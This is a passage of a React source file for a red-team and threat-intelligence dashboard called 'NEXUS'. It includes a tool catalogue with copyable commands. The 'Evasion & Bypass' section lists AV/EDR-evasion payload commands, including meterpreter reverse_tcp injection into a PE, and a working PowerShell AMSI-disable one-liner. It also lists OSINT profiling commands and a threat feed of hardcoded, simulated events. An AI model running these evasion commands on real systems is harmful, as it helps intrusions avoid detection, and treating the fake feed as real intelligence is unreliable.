    { n:"GitLeaks", d:"Secret scanning for git repos", c:"gitleaks detect --source . -v --report-format json --report-path leaks.json", risk:"low", tags:["git","secrets"] },
    { n:"Trivy", d:"Container/IaC vulnerability scanner", c:"trivy image nginx:latest / trivy fs . / trivy k8s --report summary cluster", risk:"medium", tags:["container","iac"] },
    { n:"KICS", d:"Infrastructure-as-Code security scanner", c:"kics scan -p ./terraform -o results.json --report-formats html,json", risk:"low", tags:["iac","terraform"] },
  ]},
  "👻 Evasion & Bypass": { color: "#c084fc", tools: [
    { n:"Veil Framework", d:"AV-bypassing payload generation", c:"python3 Veil.py / use python/meterpreter/rev_https / generate", risk:"critical", tags:["av","bypass"] },
    { n:"Shellter", d:"Dynamic shellcode injector for PE", c:"shellter -a -f legitapp.exe -p windows/meterpreter/reverse_tcp", risk:"critical", tags:["shellcode","pe"] },
    { n:"Donut", d:"Shellcode generator for .NET/PE/VBA/XLL", c:"donut -f 1 -i binary.exe -o shellcode.bin -a 2 -b 1", risk:"critical", tags:["shellcode","dotnet"] },
    { n:"ScareCrow", d:"EDR bypass using DLL side-loading + certs", c:"ScareCrow -I shellcode.bin -Loader dll -domain microsoft.com -Evasion KnownDLL", risk:"critical", tags:["edr","bypass"] },
    { n:"Freeze (Optiv)", d:"Golang payload for EDR evasion", c:"Freeze -I shellcode.bin -O output.exe -encrypt -process explorer.exe", risk:"critical", tags:["golang","edr"] },
    { n:"AMSI Bypass Collection", d:"PowerShell AMSI disable techniques", c:"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)", risk:"critical", tags:["amsi","powershell"] },
    { n:"Nim-based Implants", d:"Nim language for stealthy implants", c:"nim c -d:release --app:gui -d:strip implant.nim", risk:"critical", tags:["nim","stealthy"] },
    { n:"ConfuserEx + .NET obfuscation", d:".NET assembly obfuscation", c:"ConfuserEx.exe -n project.crproj / mpress / ilprotector", risk:"high", tags:["obfuscate","dotnet"] },
    { n:"Process Injection PoC", d:"Various process injection techniques", c:"// DLL Injection, Process Hollowing, Thread Hijacking, APC injection", risk:"critical", tags:["injection","process"] },
    { n:"Chameleon", d:"PowerShell script obfuscation", c:"python3 chameleon.py -i payload.ps1 -o obf.ps1 -s -v", risk:"critical", tags:["ps","obfuscate"] },
  ]},
  "🕵️ OSINT Toolkit": { color: "#f97316", tools: [
    { n:"Sherlock", d:"Username hunt across 400+ social networks", c:"python3 sherlock username --print-found --output results.txt", risk:"low", tags:["username","social"] },
    { n:"Maigret", d:"Advanced person profiling by username", c:"python3 -m maigret username --all-sites --pdf report.pdf", risk:"low", tags:["profile","username"] },
    { n:"Holehe", d:"Email → account existence checker (120+ sites)", c:"holehe email@example.com --only-used / holehe -o output.txt", risk:"low", tags:["email","check"] },
    { n:"GHunt", d:"Google account OSINT (Gmail, Maps, Calendar)", c:"python3 ghunt.py email target@gmail.com / gaia <gaia_id>", risk:"low", tags:["google","gmail"] },
    { n:"Phoneinfoga", d:"Phone number OSINT and scanning", c:"phoneinfoga scan -n +551234567890 / serve (web UI)", risk:"low", tags:["phone","scan"] },
    { n:"Social Analyzer", d:"Social media profiling API + CLI", c:"python3 -m social_analyzer --username 'target' --mode 'fast' --output pretty", risk:"low", tags:["social","api"] },
    { n:"Twint", d:"Twitter OSINT without API limits", c:"twint -u @username --since 2024-01-01 -o tweets.json --json", risk:"low", tags:["twitter","osint"] },
    { n:"instaloader", d:"Instagram profile & post downloader", c:"instaloader --stories --highlights --tagged --igtv <profile>", risk:"low", tags:["instagram","download"] },
    { n:"Creepy", d:"Geolocation from social media posts", c:"creepy (GUI) / extract GPS from photo metadata", risk:"low", tags:["geo","photo"] },
    { n:"Photon", d:"Fast web crawler for OSINT", c:"python3 photon.py -u http://target.com -l 3 -t 100 --dns --keys", risk:"low", tags:["crawl","extract"] },
  ]},
};

// ─── THREAT FEED DATA ─────────────────────────────────────────────────────────
const THREAT_EVENTS = [
  { type:"APT", sev:"critical", msg:"APT41 infrastructure pivot detected — 3 new C2 IPs active (CN origin)", time:"00:02" },
  { type:"CVE", sev:"critical", msg:"CVE-2025-0282 — Ivanti Connect Secure RCE 0-day, CVSS 9.8 — PoC public", time:"00:07" },
  { type:"MALWARE", sev:"critical", msg:"ALPHV/BlackCat v3.1 new variant evading CrowdStrike Falcon detected", time:"00:11" },
  { type:"SCAN", sev:"medium", msg:"Mass port scan from 185.220.101.0/24 (Tor exit nodes) targeting port 22,3389,5985", time:"00:16" },
  { type:"PHISH", sev:"high", msg:"Spear phishing campaign targeting Brazilian financial sector — HR lure", time:"00:22" },
  { type:"DATA", sev:"critical", msg:"Brazlian telecoms data breach: 4.2M records on dark web marketplace RaidForums2", time:"00:28" },
  { type:"BOT", sev:"high", msg:"Mirai.OMNI spreading via CVE-2024-3400 (PAN-OS) — 14K devices compromised", time:"00:34" },
  { type:"VULN", sev:"critical", msg:"VMware ESXi 0-day: unauthenticated RCE via DCERPC — patches unavailable", time:"00:41" },
  { type:"DDOS", sev:"medium", msg:"DDoS amplification 2.1Tbps using CLDAP reflection from open resolvers in LATAM", time:"00:47" },
  { type:"CRED", sev:"high", msg:"Stealer log dump: 890K unique credentials from Brazilian IPs in circulation", time:"00:53" },
];

// ─── OSINT API INTEGRATIONS ───────────────────────────────────────────────────
const OSINT_APIS = [
  { name:"VirusTotal", icon:"🦠", color:"#ff6b35", status:"active", free:true, url:"https://virustotal.com", desc:"Malware & URL scanning" },
  { name:"Shodan", icon:"🔭", color:"#00d4ff", status:"active", free:true, url:"https://shodan.io", desc:"Internet device search" },
  { name:"AbuseIPDB", icon:"🚫", color:"#ef4444", status:"active", free:true, url:"https://abuseipdb.com", desc:"IP reputation database" },
  { name:"Have I Been Pwned", icon:"💀", color:"#a855f7", status:"active", free:true, url:"https://haveibeenpwned.com", desc:"Breach lookup" },
  { name:"IPinfo.io", icon:"📍", color:"#10b981", status:"active", free:true, url:"https://ipinfo.io", desc:"IP geolocation & ASN" },
  { name:"Censys.io", icon:"🔎", color:"#f59e0b", status:"active", free:true, url:"https://censys.io", desc:"Internet scan data" },
  { name:"GreyNoise", icon:"📡", color:"#84cc16", status:"active", free:true, url:"https://greynoise.io", desc:"Internet noise analysis" },
  { name:"URLScan.io", icon:"🌐", color:"#06b6d4", status:"active", free:true, url:"https://urlscan.io", desc:"URL analysis & screenshot" },
  { name:"AlienVault OTX", icon:"👽", color:"#ec4899", status:"active", free:true, url:"https://otx.alienvault.com", desc:"Open threat exchange" },
  { name:"MalwareBazaar", icon:"🪲", color:"#ef4444", status:"active", free:true, url:"https://bazaar.abuse.ch", desc:"Malware sample database" },
  { name:"Threatfox", icon:"🦊", color:"#f97316", status:"active", free:true, url:"https://threatfox.abuse.ch", desc:"IOC sharing platform" },
  { name:"FOFA", icon:"🔍", color:"#38bdf8", status:"active", free:true, url:"https://fofa.info", desc:"Cyberspace asset mapping" },
];

// ─── UTILITY FUNCTIONS ────────────────────────────────────────────────────────
function detectIndicatorType(q) {
  if (!q) return null;
  q = q.trim();
  if (/^(?:\d{1,3}\.){3}\d{1,3}$/.test(q)) return { type: "IPv4", icon: "📍", color: "#10b981" };
  if (/^[a-f0-9]{64}$/i.test(q)) return { type: "SHA256", icon: "🔐", color: "#a855f7" };
  if (/^[a-f0-9]{40}$/i.test(q)) return { type: "SHA1", icon: "🔐", color: "#a855f7" };
  if (/^[a-f0-9]{32}$/i.test(q)) return { type: "MD5", icon: "🔐", color: "#a855f7" };
  if (/^CVE-\d{4}-\d{4,}$/i.test(q)) return { type: "CVE", icon: "⚡", color: "#ef4444" };
  if (/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(q)) return { type: "Email", icon: "📧", color: "#ec4899" };
  if (/^https?:\/\//.test(q)) return { type: "URL", icon: "🌐", color: "#06b6d4" };
  if (/^(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$/.test(q)) return { type: "Domain", icon: "🌐", color: "#00d4ff" };
  if (/^(AS)\d+$/i.test(q)) return { type: "ASN", icon: "🔀", color: "#f59e0b" };
  if (/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\/\d{1,2}$/.test(q)) return { type: "CIDR", icon: "🔲", color: "#10b981" };
  return { type: "Username / Keyword", icon: "🔤", color: "#888" };
}

function detectAgent(text) {
  const t = text.toLowerCase();
  for (const [key, agent] of Object.entries(AGENTS)) {
    if (key === "auto") continue;
    if (agent.keywords?.some(kw => t.includes(kw))) return key;
  }
  return "threat";
}

function selectBestModel(agentId, providers) {
  const agent = AGENTS[agentId];
  if (!agent || agentId === "auto") return { provider: "anthropic", model: "claude-sonnet-4-20250514" };
  const prefProvider = agent.preferredProvider;
  const prefModel = agent.preferredModel;
  // Check if preferred provider has a key
  if (prefProvider === "anthropic") return { provider: "anthropic", model: prefModel };
  if (providers[prefProvider]) return { provider: prefProvider, model: prefModel };
  // Fallback chain
  if (providers.groq) return { provider: "groq", model: "llama-3.3-70b-versatile" };
  if (providers.openrouter) return { provider: "openrouter", model: "mistralai/mistral-7b-instruct:free" };
  return { provider: "anthropic", model: "claude-sonnet-4-20250514" };
}

async function callAI({ provider, model, messages, systemPrompt, apiKeys }) {
  const key = apiKeys[provider];

  if (provider === "anthropic") {
    const res = await fetch("https://api.anthropic.com/v1/messages", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        model: "claude-sonnet-4-20250514",
        max_tokens: 1000,
        system: systemPrompt,
        messages: messages.map(m => ({ role: m.role === "assistant" ? "assistant" : "user", content: m.content }))
      })
    });
    const d = await res.json();
    if (d.error) throw new Error(d.error.message);
    return d.content?.map(b => b.text || "").join("") || "";
  }

  if (provider === "groq") {
    if (!key) throw new Error("Groq API key not set. Add it in ⚙️ Settings.");
    const res = await fetch("https://api.groq.com/openai/v1/chat/completions", {
      method: "POST",
      headers: { "Content-Type": "application/json", "Authorization": `Bearer ${key}` },
      body: JSON.stringify({
        model, max_tokens: 1000, temperature: 0.7,
        messages: [
          { role: "system", content: systemPrompt },
          ...messages.map(m => ({ role: m.role, content: m.content }))
        ]
      })
    });
    const d = await res.json();
    if (d.error) throw new Error(d.error.message);
    return d.choices?.[0]?.message?.content || "";
  }

  if (provider === "openrouter") {
    if (!key) throw new Error("OpenRouter API key not set. Add it in ⚙️ Settings.");
    const res = await fetch("https://openrouter.ai/api/v1/chat/completions", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "Authorization": `Bearer ${key}`,
        "HTTP-Referer": "https://nexus-platform.io",
        "X-Title": "NEXUS Intelligence Platform"
      },
      body: JSON.stringify({
        model, max_tokens: 1000,
        messages: [
          { role: "system", content: systemPrompt },
          ...messages.map(m => ({ role: m.role, content: m.content }))
        ]
      })
    });
    const d = await res.json();
    if (d.error) throw new Error(d.error.message || JSON.stringify(d.error));
    return d.choices?.[0]?.message?.content || "";
  }

  if (provider === "huggingface") {
    if (!key) throw new Error("HuggingFace API key not set. Add it in ⚙️ Settings.");
    const lastMsg = messages[messages.length - 1]?.content || "";
    const res = await fetch(`https://api-inference.huggingface.co/models/${model}`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Authorization": `Bearer ${key}` },
      body: JSON.stringify({ inputs: `${systemPrompt}\n\nUser: ${lastMsg}\n\nAssistant:`, parameters: { max_new_tokens: 500 } })
    });
    const d = await res.json();
    if (d.error) throw new Error(d.error);
    if (Array.isArray(d)) return d[0]?.generated_text?.split("Assistant:").pop()?.trim() || "";
    return d.generated_text || "";
  }

  throw new Error(`Unknown provider: ${provider}`);
}

// ─── MINI COMPONENTS ─────────────────────────────────────────────────────────
const RISK_STYLE = {
  low: { bg: "rgba(16,185,129,.12)", border: "#10b981", text: "#10b981", label: "LOW" },
  medium: { bg: "rgba(245,158,11,.12)", border: "#f59e0b", text: "#f59e0b", label: "MED" },
  high: { bg: "rgba(239,68,68,.12)", border: "#ef4444", text: "#ef4444", label: "HIGH" },
  critical: { bg: "rgba(168,85,247,.12)", border: "#a855f7", text: "#a855f7", label: "CRIT" },
};

function RiskBadge({ r }) {
  const s = RISK_STYLE[r] || RISK_STYLE.low;
  return <span style={{ background: s.bg, border: `1px solid ${s.border}`, color: s.text, borderRadius: 3, padding: "1px 7px", fontSize: 10, fontWeight: 700, fontFamily: "monospace", letterSpacing: ".08em" }}>{s.label}</span>;
}

function Pulse({ color = "#ef4444" }) {
  return <span style={{ display: "inline-block", width: 8, height: 8, borderRadius: "50%", background: color, boxShadow: `0 0 8px ${color}`, animation: "nx-pulse 1.4s ease-in-out infinite" }} />;
}

function SectionTitle({ icon, title, sub, color = "#00d4ff", right }) {
  return (
    <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 16 }}>
      <div>
        <div style={{ color, fontFamily: "'Orbitron',monospace", fontSize: 13, fontWeight: 700, letterSpacing: ".1em", display: "flex", alignItems: "center", gap: 8 }}>
          <span>{icon}</span> {title}
        </div>
        {sub && <div style={{ color: "#444", fontSize: 11, fontFamily: "monospace", marginTop: 2 }}>{sub}</div>}
      </div>
      {right}
    </div>
  );
}

function Panel({ children, style = {} }) {
  return <div style={{ background: "rgba(8,11,18,.85)", border: "1px solid rgba(255,255,255,.07)", borderRadius: 10, padding: 18, ...style }}>{children}</div>;
}

function StatCard({ label, value, delta, color, icon }) {
  return (
    <div style={{ background: "rgba(8,11,18,.9)", border: `1px solid ${color}22`, borderRadius: 10, padding: "14px 18px", borderTop: `2px solid ${color}` }}>
      <div style={{ display: "flex", justifyContent: "space-between", alignItems: "flex-start" }}>
        <div>
          <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace", letterSpacing: ".1em", marginBottom: 6 }}>{label}</div>
          <div style={{ color, fontFamily: "'Orbitron',monospace", fontSize: 22, fontWeight: 900 }}>{value}</div>
          {delta && <div style={{ color: "#10b981", fontSize: 10, fontFamily: "monospace", marginTop: 4 }}>▲ {delta}</div>}
        </div>
        <span style={{ fontSize: 20, opacity: .6 }}>{icon}</span>
      </div>
    </div>
  );
}

// ─── NETWORK MAP CANVAS ───────────────────────────────────────────────────────
function NetworkCanvas() {
  const ref = useRef(null);
  useEffect(() => {
    const c = ref.current; if (!c) return;
    const ctx = c.getContext("2d");
    const W = c.width, H = c.height;
    const nodes = Array.from({ length: 35 }, (_, i) => ({
      x: Math.random() * W, y: Math.random() * H,
      vx: (Math.random() - .5) * .35, vy: (Math.random() - .5) * .35,
      r: Math.random() * 3.5 + 1.5,
      c: ["#00d4ff","#ef4444","#a855f7","#10b981","#f59e0b","#ec4899"][i % 6]
    }));
    const pkts = []; let f = 0;
    const anim = () => {
      ctx.fillStyle = "rgba(4,6,10,.18)";
      ctx.fillRect(0, 0, W, H);
      nodes.forEach(n => {
        n.x += n.vx; n.y += n.vy;
        if (n.x < 0 || n.x > W) n.vx *= -1;
        if (n.y < 0 || n.y > H) n.vy *= -1;
        const g = ctx.createRadialGradient(n.x, n.y, 0, n.x, n.y, n.r * 5);
        g.addColorStop(0, n.c + "55"); g.addColorStop(1, "transparent");
        ctx.beginPath(); ctx.arc(n.x, n.y, n.r * 5, 0, Math.PI * 2);
        ctx.fillStyle = g; ctx.fill();
        ctx.beginPath(); ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
        ctx.fillStyle = n.c; ctx.fill();
      });
      for (let i = 0; i < nodes.length; i++) for (let j = i + 1; j < nodes.length; j++) {
        const dx = nodes[i].x - nodes[j].x, dy = nodes[i].y - nodes[j].y;
        const d = Math.sqrt(dx*dx + dy*dy);
        if (d < 95) {
          ctx.beginPath(); ctx.moveTo(nodes[i].x, nodes[i].y); ctx.lineTo(nodes[j].x, nodes[j].y);
          ctx.strokeStyle = `rgba(0,212,255,${.07 * (1 - d/95)})`; ctx.lineWidth = .6; ctx.stroke();
        }
      }
      if (f % 45 === 0) {
        const a = nodes[Math.floor(Math.random() * nodes.length)];
        const b = nodes[Math.floor(Math.random() * nodes.length)];
        pkts.push({ x: a.x, y: a.y, tx: b.x, ty: b.y, t: 0, c: a.c });
      }
      pkts.forEach((p, i) => {
        p.t += .018;
        const x = p.x + (p.tx - p.x) * p.t, y = p.y + (p.ty - p.y) * p.t;
        ctx.beginPath(); ctx.arc(x, y, 2, 0, Math.PI * 2);
        ctx.fillStyle = p.c; ctx.fill();
        if (p.t >= 1) pkts.splice(i, 1);
      });
      f++; requestAnimationFrame(anim);
    };
    anim();
  }, []);
  return <canvas ref={ref} width={520} height={240} style={{ width: "100%", height: 240, borderRadius: 8 }} />;
}

// ─── TOOL CARD ────────────────────────────────────────────────────────────────
function ToolCard({ tool, catColor }) {
  const [open, setOpen] = useState(false);
  const [copied, setCopied] = useState(false);
  const copy = e => { e.stopPropagation(); navigator.clipboard.writeText(tool.c); setCopied(true); setTimeout(() => setCopied(false), 1500); };
  return (
    <div onClick={() => setOpen(o => !o)} style={{
      background: "rgba(6,8,14,.8)", border: `1px solid ${open ? catColor + "66" : "rgba(255,255,255,.06)"}`,
      borderRadius: 7, padding: "10px 13px", cursor: "pointer", transition: "border .15s",
      boxShadow: open ? `0 0 12px ${catColor}22` : "none"
    }}>
      <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center" }}>
        <div style={{ display: "flex", alignItems: "center", gap: 9 }}>
          <span style={{ color: catColor, fontFamily: "monospace", fontWeight: 700, fontSize: 13 }}>{tool.n}</span>
          <RiskBadge r={tool.risk} />
        </div>
        <div style={{ display: "flex", gap: 5 }}>
          {tool.tags.map(t => <span key={t} style={{ background: "rgba(255,255,255,.04)", border: "1px solid rgba(255,255,255,.09)", borderRadius: 3, padding: "1px 6px", fontSize: 9, color: "#666", fontFamily: "monospace" }}>{t}</span>)}
        </div>
      </div>
      <p style={{ color: "#666", fontSize: 11, fontFamily: "monospace", margin: "5px 0 0" }}>{tool.d}</p>
      {open && (
        <div style={{ marginTop: 10, background: "rgba(0,0,0,.55)", borderRadius: 6, padding: "8px 12px", display: "flex", justifyContent: "space-between", alignItems: "center", border: `1px solid ${catColor}33` }}>
          <code style={{ color: catColor, fontSize: 11, fontFamily: "monospace", flex: 1, wordBreak: "break-all" }}>$ {tool.c}</code>
          <button onClick={copy} style={{ background: copied ? "rgba(16,185,129,.15)" : "rgba(255,255,255,.04)", border: `1px solid ${copied ? "#10b981" : "rgba(255,255,255,.12)"}`, color: copied ? "#10b981" : "#888", borderRadius: 4, padding: "3px 10px", cursor: "pointer", fontSize: 11, fontFamily: "monospace", marginLeft: 10, whiteSpace: "nowrap" }}>
            {copied ? "✓ OK" : "COPY"}
          </button>
        </div>
      )}
    </div>
  );
}

// ─── MAIN APP ─────────────────────────────────────────────────────────────────
export default function NexusPlatform() {
  const [tab, setTab] = useState("dashboard");
  const [time, setTime] = useState(new Date());

  // AI State
  const [apiKeys, setApiKeys] = useState({ groq: "", openrouter: "", huggingface: "" });
  const [selectedAgent, setSelectedAgent] = useState("auto");
  const [selectedProvider, setSelectedProvider] = useState("anthropic");
  const [selectedModel, setSelectedModel] = useState("claude-sonnet-4-20250514");
  const [autoSelect, setAutoSelect] = useState(true);
  const [chatHistory, setChatHistory] = useState([
    { role: "assistant", content: "🔴 NEXUS INTELLIGENCE PLATFORM ONLINE\n\nSou o NEXUS AI — seu agente de inteligência com acesso completo ao sistema. Posso:\n\n• 🔍 Investigar alvos (IP, domínio, hash, email, username)\n• ⚡ Analisar ameaças, CVEs e IOCs\n• ⚔️ Suporte a red team e pentest (uso autorizado)\n• 🦠 Análise de malware e reverse engineering\n• 🔬 Forense digital e resposta a incidentes\n• ☁️ Segurança cloud (AWS, Azure, GCP)\n• 📊 Geração de relatórios de inteligência\n\nDigite sua consulta. Seleção automática de agente ativada.", agent: "auto", provider: "anthropic", model: "claude-sonnet-4-20250514" }
  ]);
  const [chatInput, setChatInput] = useState("");
  const [chatLoading, setChatLoading] = useState(false);
  const [currentAgent, setCurrentAgent] = useState(null);
  const chatEndRef = useRef(null);

  // Intel Search
  const [searchQuery, setSearchQuery] = useState("");
  const [searchResult, setSearchResult] = useState(null);
  const [searchLoading, setSearchLoading] = useState(false);

  // Arsenal
  const [arsenalCat, setArsenalCat] = useState("🔍 Reconnaissance");
  const [arsenalSearch, setArsenalSearch] = useState("");
  const [arsenalRisk, setArsenalRisk] = useState("all");

  // Settings
  const [settingsSaved, setSettingsSaved] = useState(false);

  useEffect(() => { const t = setInterval(() => setTime(new Date()), 1000); return () => clearInterval(t); }, []);
  useEffect(() => { chatEndRef.current?.scrollIntoView({ behavior: "smooth" }); }, [chatHistory]);

  const activeProviders = useMemo(() => {
    const p = { anthropic: true };
    if (apiKeys.groq?.trim()) p.groq = true;
    if (apiKeys.openrouter?.trim()) p.openrouter = true;
    if (apiKeys.huggingface?.trim()) p.huggingface = true;
    return p;
  }, [apiKeys]);

  const sendChat = useCallback(async () => {
    if (!chatInput.trim() || chatLoading) return;
    const userMsg = chatInput.trim();
    setChatInput("");
    setChatLoading(true);

    // Determine agent
    let agentId = selectedAgent;
    let resolvedProvider = selectedProvider;
    let resolvedModel = selectedModel;

    if (autoSelect || agentId === "auto") {
      agentId = detectAgent(userMsg);
      const best = selectBestModel(agentId, activeProviders);
      resolvedProvider = best.provider;
      resolvedModel = best.model;
    }

    const agent = AGENTS[agentId] || AGENTS.threat;
    setCurrentAgent({ ...agent, resolvedProvider, resolvedModel });

    const newHistory = [...chatHistory, { role: "user", content: userMsg }];
    setChatHistory(newHistory);

    try {
      const response = await callAI({
        provider: resolvedProvider,
        model: resolvedModel,
        messages: newHistory.filter(m => m.role !== "assistant" || !m.content.includes("NEXUS INTELLIGENCE PLATFORM ONLINE")),
        systemPrompt: agent.systemPrompt,
        apiKeys
      });
      setChatHistory(h => [...h, { role: "assistant", content: response, agent: agentId, provider: resolvedProvider, model: resolvedModel }]);
    } catch (err) {
      setChatHistory(h => [...h, { role: "assistant", content: `⚠️ **AGENT ERROR**: ${err.message}\n\nVerifique as configurações de API em ⚙️ Settings.`, agent: agentId, provider: resolvedProvider, model: resolvedModel, error: true }]);
    }
    setChatLoading(false);
    setCurrentAgent(null);
  }, [chatInput, chatLoading, selectedAgent, selectedProvider, selectedModel, autoSelect, activeProviders, chatHistory, apiKeys]);

  const runSearch = useCallback(async () => {
    if (!searchQuery.trim() || searchLoading) return;
    setSearchLoading(true); setSearchResult(null);
    const indicator = detectIndicatorType(searchQuery);
    try {
      const response = await callAI({
        provider: "anthropic", model: "claude-sonnet-4-20250514",
        messages: [{ role: "user", content: `Analyze this ${indicator?.type || "indicator"}: "${searchQuery}"\n\nReturn ONLY valid JSON (no markdown fences) with this exact structure:\n{\n"indicator":"${searchQuery}","type":"${indicator?.type}","risk_score":<0-100>,"risk_level":"<low|medium|high|critical>","summary":"<3 sentence technical summary>","asn":"<ASN if IP>","country":"<country>","hosting":"<hosting provider>","findings":[{"category":"...","value":"...","confidence":"<high|medium|low>"}],"related_iocs":["<ioc>"],"mitre_techniques":["T<id>: <name>"],"threat_actors":["<actor>"],"campaigns":["<campaign>"],"recommendations":["<action>"],"detection_rules":["<rule concept>"],"tags":["<tag>"],"references":["<url>"]}\nBe technically accurate and comprehensive.` }],
        systemPrompt: "You are a cybersecurity threat intelligence API. Return only valid JSON.",
        apiKeys
      });
      const clean = response.replace(/```json|```/g, "").trim();
      setSearchResult(JSON.parse(clean));
    } catch (e) {
      setSearchResult({ error: `Analysis failed: ${e.message}` });
    }
    setSearchLoading(false);
  }, [searchQuery, searchLoading, apiKeys]);

  const saveSettings = () => { setSettingsSaved(true); setTimeout(() => setSettingsSaved(false), 2000); };

  const TABS = [
    { id: "dashboard", label: "⬡ DASHBOARD" },
    { id: "chat", label: "🤖 AI AGENTS" },
    { id: "search", label: "🔎 INTEL SEARCH" },
    { id: "arsenal", label: "⚔️ RED TEAM" },
    { id: "apis", label: "🔗 INTEGRATIONS" },
    { id: "settings", label: "⚙️ SETTINGS" },
  ];

  const arcCat = ARSENAL[arsenalCat];
  const filteredTools = arcCat?.tools.filter(t =>
    (!arsenalSearch || t.n.toLowerCase().includes(arsenalSearch.toLowerCase()) || t.d.toLowerCase().includes(arsenalSearch.toLowerCase()) || t.tags.some(tag => tag.includes(arsenalSearch.toLowerCase()))) &&
    (arsenalRisk === "all" || t.risk === arsenalRisk)
  ) || [];

  const totalTools = Object.values(ARSENAL).reduce((a, c) => a + c.tools.length, 0);

  return (
    <div style={{ minHeight: "100vh", background: "#04060a", color: "#e2e8f0", fontFamily: "monospace", overflow: "hidden" }}>
      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=Orbitron:wght@400;700;900&family=Share+Tech+Mono&display=swap');
        *{box-sizing:border-box;margin:0;padding:0;}
        ::-webkit-scrollbar{width:3px;height:3px;}
        ::-webkit-scrollbar-track{background:rgba(0,0,0,.3);}
        ::-webkit-scrollbar-thumb{background:rgba(0,212,255,.25);border-radius:2px;}
        @keyframes nx-pulse{0%,100%{opacity:1;}50%{opacity:.3;}}
        @keyframes nx-slide{from{opacity:0;transform:translateY(-8px);}to{opacity:1;transform:translateY(0);}}
        @keyframes nx-scan{0%{transform:translateY(-100%);}100%{transform:translateY(100vh);}}
        @keyframes nx-glow{0%,100%{box-shadow:0 0 8px #00d4ff44;}50%{box-shadow:0 0 20px #00d4ff88;}}
        .nx-title{font-family:'Orbitron',monospace;}
        .nx-mono{font-family:'Share Tech Mono',monospace;}
        .nx-scanline{position:fixed;top:0;left:0;right:0;height:2px;background:linear-gradient(90deg,transparent,rgba(0,212,255,.15),transparent);animation:nx-scan 8s linear infinite;pointer-events:none;z-index:9999;}
        .nx-tab-btn:hover{color:#00d4ff!important;background:rgba(0,212,255,.06)!important;}
        .nx-tool-cat:hover{background:rgba(255,255,255,.04)!important;}
        input:focus{outline:none!important;}
        textarea:focus{outline:none!important;}
        pre{white-space:pre-wrap;word-break:break-word;}
        .nx-msg{animation:nx-slide .3s ease;}
      `}</style>
      <div className="nx-scanline" />

      {/* ── HEADER ── */}
      <div style={{ borderBottom: "1px solid rgba(0,212,255,.1)", background: "rgba(4,6,10,.97)", backdropFilter: "blur(16px)", padding: "0 20px", position: "sticky", top: 0, zIndex: 100, display: "flex", alignItems: "center", gap: 14, height: 52 }}>
        <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
          <div style={{ position: "relative", width: 28, height: 28, animation: "nx-glow 3s ease-in-out infinite" }}>
            <div style={{ position: "absolute", inset: 0, border: "1.5px solid #00d4ff", borderRadius: "50%", animation: "nx-pulse 2s infinite" }} />
            <div style={{ position: "absolute", inset: 7, background: "#00d4ff", clipPath: "polygon(50% 0%,100% 50%,50% 100%,0% 50%)" }} />
          </div>
          <span className="nx-title" style={{ fontSize: 16, fontWeight: 900, color: "#00d4ff", letterSpacing: ".15em" }}>NEXUS</span>
          <span style={{ color: "#ef4444", fontSize: 10, fontFamily: "'Orbitron',monospace", fontWeight: 700, border: "1px solid #ef444444", padding: "1px 7px", borderRadius: 3 }}>RED TEAM v4</span>
        </div>

        <div style={{ flex: 1, display: "flex", gap: 2 }}>
          {TABS.map(t => (
            <button key={t.id} className="nx-tab-btn" onClick={() => setTab(t.id)} style={{
              background: tab === t.id ? "rgba(0,212,255,.08)" : "transparent",
              border: "none", borderBottom: `2px solid ${tab === t.id ? "#00d4ff" : "transparent"}`,
              color: tab === t.id ? "#00d4ff" : "#444", padding: "0 14px", height: 52,
              cursor: "pointer", fontFamily: "monospace", fontSize: 11, fontWeight: 700,
              transition: "all .15s", letterSpacing: ".05em"
            }}>{t.label}</button>
          ))}
        </div>

        <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
          <div style={{ display: "flex", gap: 6 }}>
            {Object.entries(activeProviders).map(([p]) => (
              <span key={p} style={{ fontSize: 10, fontFamily: "monospace", color: "#10b981", background: "rgba(16,185,129,.1)", border: "1px solid rgba(16,185,129,.2)", borderRadius: 3, padding: "2px 6px" }}>
                {AI_PROVIDERS[p]?.icon} {AI_PROVIDERS[p]?.name}
              </span>
            ))}
          </div>
          <div style={{ textAlign: "right" }}>
            <div className="nx-mono" style={{ color: "#00d4ff", fontSize: 12 }}>{time.toLocaleTimeString("en-US", { hour12: false })}</div>
            <div style={{ color: "#333", fontSize: 9 }}>UTC-3 · BRT</div>
          </div>
          <div style={{ background: "rgba(16,185,129,.12)", border: "1px solid #10b981", borderRadius: 5, padding: "3px 9px", fontSize: 10, color: "#10b981", fontWeight: 700, display: "flex", alignItems: "center", gap: 5 }}>
            <Pulse color="#10b981" /> LIVE
          </div>
        </div>
      </div>

      {/* ── CONTENT ── */}
      <div style={{ padding: 20, maxWidth: 1700, margin: "0 auto", minHeight: "calc(100vh - 52px)" }}>

        {/* ════════════════════ DASHBOARD ════════════════════ */}
        {tab === "dashboard" && (
          <div style={{ display: "flex", flexDirection: "column", gap: 16 }}>
            {/* Stats Row */}
            <div style={{ display: "grid", gridTemplateColumns: "repeat(5,1fr)", gap: 10 }}>
              <StatCard label="ACTIVE THREATS" value="3,841" delta="+24 (1h)" color="#ef4444" icon="🔴" />
              <StatCard label="IOCs TRACKED" value="187,429" delta="+1,204" color="#f59e0b" icon="🟡" />
              <StatCard label="AI AGENTS ACTIVE" value={Object.keys(AGENTS).length - 1} color="#a855f7" icon="🤖" />
              <StatCard label="OPEN INVESTIGATIONS" value="47" delta="+5" color="#00d4ff" icon="🔵" />
              <StatCard label="THREAT FEEDS" value="47/47" delta="100% UP" color="#10b981" icon="🟢" />
            </div>

            {/* Network Map + Threat Feed */}
            <div style={{ display: "grid", gridTemplateColumns: "1.4fr 1fr", gap: 14 }}>
              <Panel>
